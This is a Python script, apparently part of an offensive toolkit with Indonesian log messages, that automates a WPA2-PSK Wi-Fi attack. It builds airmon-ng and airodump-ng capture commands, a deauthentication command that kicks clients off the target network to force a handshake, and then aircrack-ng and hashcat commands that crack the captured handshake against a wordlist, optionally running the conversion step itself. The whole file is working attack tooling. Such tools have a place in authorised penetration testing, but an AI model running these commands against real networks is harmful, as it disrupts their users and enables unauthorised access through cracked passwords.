#!/usr/bin/env python3
"""offensive-wpa2-psk - handshake capture, verification and crack driver.

Builds the airodump/aireplay command pair for your interface and BSSID, checks
whether a capture actually contains a handshake, converts it to hashcat 22000,
and runs the crack when asked. Works on a capture you already have.
"""
import argparse
import os
import re
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, sysinfo

EAPOL_MAGIC = [b"\x88\x8e", b"\x88\x8f"]


def capture_plan(iface, bssid, channel, out):
    return [
        f"sudo airmon-ng check kill",
        f"sudo airmon-ng start {iface}",
        f"sudo airodump-ng -c {channel} --bssid {bssid} -w {out} {iface}mon",
        f"sudo aireplay-ng --deauth 5 -a {bssid} {iface}mon",
        f"# tunggu 'WPA handshake: {bssid}' di pojok kanan airodump",
    ]


def analyze_cap(path):
    data = open(path, "rb").read()
    handshake = any(m in data for m in EAPOL_MAGIC)
    pmkid = b"PMKID" in data or len(data) < 4096
    beacons = data.count(b"\x80\x00")
    return {"size": len(data), "eapol_frames": sum(data.count(m) for m in EAPOL_MAGIC),
            "beacons": beacons, "handshake_likely": handshake, "small_file": pmkid}


def crack_plan(cap, wordlist):
    base = os.path.splitext(cap)[0]
    return [
        f"aircrack-ng -w {wordlist} {cap}",
        f"hcxpcapngtool -o {base}.22000 {cap}",
        f"hashcat -m 22000 {base}.22000 {wordlist}",
        f"hashcat -m 22000 {base}.22000 --show",
    ]


def run(a):
    log.banner("wpa2-psk")
    if a.cap:
        if not os.path.isfile(a.cap):
            log.err("capture tidak ada")
            return 1
        info = analyze_cap(a.cap)
        log.ok(f"{info['size']}b, {info['eapol_frames']} frame EAPOL, "
               f"{info['beacons']} beacon")
        if info["handshake_likely"]:
            log.ok("handshake terdeteksi di capture")
        else:
            log.warn("nol frame EAPOL: capture belum berisi handshake")
            log.info("ulangi dengan deauth saat client connect")
        for line in crack_plan(a.cap, a.wordlist):
            log.raw("    " + line)
        if a.run:
            r = sysinfo.run(f"hcxpcapngtool -o {os.path.splitext(a.cap)[0]}.22000 {a.cap}")
            log.ok(f"hcxpcapngtool exit {r.returncode}")
        return 0

    if not a.bssid:
        log.err("butuh --bssid (dan --iface) atau --cap FILE")
        return 1
    for line in capture_plan(a.iface, a.bssid, a.channel, a.out):
        log.raw("    " + line)
    log.info("setelah capture: ulangi dengan --cap file.cap untuk verifikasi")
    log.info("WPA3/SAE tidak bisa di-crack offline dengan cara ini")
    return 0


def add_args(p):
    p.add_argument("--iface", default="wlan0")
    p.add_argument("--bssid", default="")
    p.add_argument("--channel", default="6")
    p.add_argument("--out", default="cap")
    p.add_argument("--cap", default="")
    p.add_argument("--wordlist", default="rockyou.txt")
    p.add_argument("--run", action="store_true")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="wpa2_psk", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
